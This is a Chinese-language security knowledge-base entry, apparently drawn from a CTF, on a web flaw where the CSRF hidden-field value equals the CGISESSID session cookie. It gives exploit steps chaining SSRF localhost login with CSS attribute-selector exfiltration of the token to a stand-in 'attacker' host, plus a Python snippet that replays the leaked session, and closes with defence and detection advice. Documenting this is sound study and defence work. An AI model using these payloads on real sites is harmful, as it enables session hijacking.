---
id: web-generic-auth-csrf-equals-session-id-cookie-impersonation
title: CSRF 隐藏域值等于会话 Cookie（CGISESSID）：泄露 csrf 即得会话 ID，改写 Cookie 即可冒用已登录会话
type: scenario
domain: web
path: web/generic/auth/cookie
technique: csrf-token-equals-session-id-cookie-forgery
tags:
- web
- session
- csrf
- cookie
- session-hijack
- cookie-forgery
- auth
- ctf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1409
  verified_at: '2026-12-20T06:16:45+08:00'
  notes: 已对照原文核对 csrf 隐藏域与 CGISESSID 同值及改 Cookie 冒用会话思路；原文未说明具体实现原因，未实测
url: /docs/web/generic/auth/cookie/web-generic-auth-csrf-equals-session-id-cookie-impersonation/
draft: false
kb_aliases:
- CSRF 值等于 Session ID
- csrf 与会话 Cookie 同值
- CGISESSID 伪造
- 泄露 CSRF 即会话劫持
- csrf token 复用为会话标识
---

## 一句话结论

当站点的 CSRF 令牌机制直接把会话标识（如 `CGISESSID` 的值）当作 csrf 隐藏域的值时，任何能读到该隐藏域的手段（CSS 属性选择器外带、XSS、缓存/日志泄露等）都会同时泄露会话 Cookie；把它设为浏览器的 `CGISESSID` 即可直接冒用该会话，绕过“本地网络登录”之类只挂在会话上的信任标记，且无需密码或额外令牌。

## 原理

- **令牌复用**：正常 CSRF 令牌应是与会话 ID 独立、不可预测且不在 Cookie 中出现的随机值；这里预览页 `<input type="hidden" name="csrf" value="...">` 的值与浏览器 `Cookie: CGISESSID=...` 完全相同（作者实测同值），说明 CSRF 令牌就是会话 ID 本身（原文未说明具体实现原因，此为由现象得出的判断）。
- **泄露面被放大**：会话 Cookie 通常有 HttpOnly 不能读，但 CSRF 令牌必须出现在页面里（隐藏域/表单/JS）供正常提交使用；一旦页面可被选择器匹配或脚本读取，读取 csrf 就等于读取 session id。
- **为何能变成会话接管**：会话 Cookie 是 bearer 凭据，服务端只按 Cookie 值查会话。获得 csrf 值后，攻击者在自己浏览器里设置同名 Cookie，就被视为对应会话的已认证用户——包括该会话在登录时记录的来源属性（如“来自 localhost/本地网络的登录”）。
- **典型组合**：目标功能仅在“本地网络登录”的会话可见（如本地上传）；攻击者先用 SSRF 让服务端以自己账号从 localhost 登录出一个本地会话，再通过 CSS 注入外带该页面上的 csrf（= 该本地会话的 CGISESSID），最后改 Cookie 冒用这个本地会话，解锁受限功能。
- **与普通 CSRF 的区别**：本缺陷不是“跨站请求伪造”本身，而是“CSRF 令牌 == 会话标识”的密钥复用；危害方向是会话泄露/冒用（ Confidentiality/Integrity of session），防御也应是让两者彻底无关。
- **边界**：若 csrf 令牌是独立随机值、与会话 ID 无关，或 Cookie 之外还校验请求来源/设备绑定/短时签名，本手法只得到 csrf 而不得到会话；若会话被服务端按 IP 实时绑定并校验当前请求 IP，则冒用后仍会被拦。

## 触发条件

- 应用把 CSRF 隐藏域/令牌的值与会话 Cookie（session id）设为同一值，或令牌可直接推断/还原出会话 ID。
- 攻击者能把 CSRF 令牌值泄露出来（CSS 属性选择器外带、XSS、错误信息、日志、缓存等）。
- 会话仅凭 Cookie 值识别（bearer），没有额外的设备/IP 绑定、二次校验或签名。
- 该会话拥有攻击者想获得的属性或权限（例如登录来源为 localhost、管理员会话等）。

## 利用步骤

1. 登录自己的普通账号，抓取页面中的 CSRF 隐藏域（如 `name="csrf"` 的 value）并与浏览器 `Cookie: CGISESSID=<值>` 对比，确认两者同值。
2. 确认会话 Cookie 仅凭值识别：把同一值改写到另一个浏览器/会话中，请求需要登录的页面仍成功。
3. 选择泄露通道读取目标会话页面上的 csrf：例如 CSS 注入时用 `input[value^="<前缀><候选>"] { background: url(http://attacker/?csrf=<前缀><候选>) }` 逐位外带（前缀卡住时用 `input[value$="<候选><后缀>"]` 从尾部补齐）。
4. 在需要目标会话上下文时先用 SSRF（如 `http://0.0.0.0/?user=...&pass=...&action=login`）在服务端生成该会话的页面，再触发 CSS 外带。
5. 汇总外带值为完整 csrf 字符串；把它设为攻击者浏览器的 `CGISESSID=<csrf>`。
6. 访问仅该会话可见的功能（本地上传/管理入口等）验证已冒用成功；如会话有效期短，尽快完成后续利用。

## PoC

```text
# 1) 观察：预览页隐藏域 <input type="hidden" name="csrf" value="405b0d4750c3371e26f519">
#    浏览器 Cookie: CGISESSID=405b0d4750c3371e26f519   -> 同值
# 2) 泄露：CSS 外带（每轮 16 条规则），回连 /?csrf=<probe> 命中即推进一位：
input[value^="405b0d4750c3371e26f51"] { background: url(http://attacker/?csrf=405b0d4750c3371e26f51) }
# 3) 冒用：浏览器设置 Cookie 后访问受限页面
Cookie: CGISESSID=405b0d4750c3371e26f519
```

```python
# 冒用验证（requests）
import requests
s = requests.Session()
s.cookies.set("CGISESSID", "<leaked_csrf>", domain="<target>")
r = s.get("http://<target>/upload")     # 仅本地登录会话可见的页面
print(r.status_code, "Upload" in r.text)
```

## 变体与关联

- 关联原语：[[web-generic-xs-leaks-css-attribute-selector-exfil]]（从隐藏域外带 csrf）、[[web-generic-auth-ssrf-localhost-login-css-csrf-session-cookie]]（本缺陷在 SSRF 本地会话链中的应用）。
- 相关令牌缺陷：[[web-generic-csrf-token-not-bound-to-session-cross-account-reuse]]（CSRF 令牌未绑定会话）、[[web-generic-csrf-token-non-session-cookie-set-cookie-injection]]（双重提交 cookie 注入）、[[web-generic-auth-cookie-base64-identity-forgery]] / [[web-generic-auth-cookie-md5-password-cookkey-ver-forge]] 等其他 Cookie 伪造路径。
- 变体：csrf 值为会话 ID 的哈希/截断/前缀时，若可离线枚举或值本身即 sid（本例），同样可直接伪造；若页面把 csrf 暴露在 JS 变量/URL 中则更易泄露。
- 边界：CSRF 与会话解绑、Cookie 绑定设备/IP/签名、会话随敏感操作轮换或要求二次认证时，仅凭 csrf 无法冒用。

## 检测与防御

- **令牌分离**：CSRF 令牌必须由独立 CSPRNG 生成、与 session id 无任何派生关系，并在会话轮换/登录后重新生成；禁止把 session id 直接或可逆变换后当 csrf。
- **Cookie 加固**：会话 Cookie 设 `HttpOnly`、`Secure`、`SameSite`；登录与敏感操作后轮换会话 ID；服务端校验会话与设备/来源的一致性，不把“登录来源”当作唯一信任依据。
- **页面防泄露**：防止 CSS/HTML 注入（输入编码、CSP 限制外域资源）；隐藏域值不放在可被选择器匹配的敏感上下文。
- **检测**：一次登录下 csrf 值与 Cookie 值一致可被基线检测；关注同一会话在不同 IP/UA 下复用、短时间跨浏览器使用同一 `CGISESSID`，以及对同页面高频、渐进式的 CSS/外带请求。
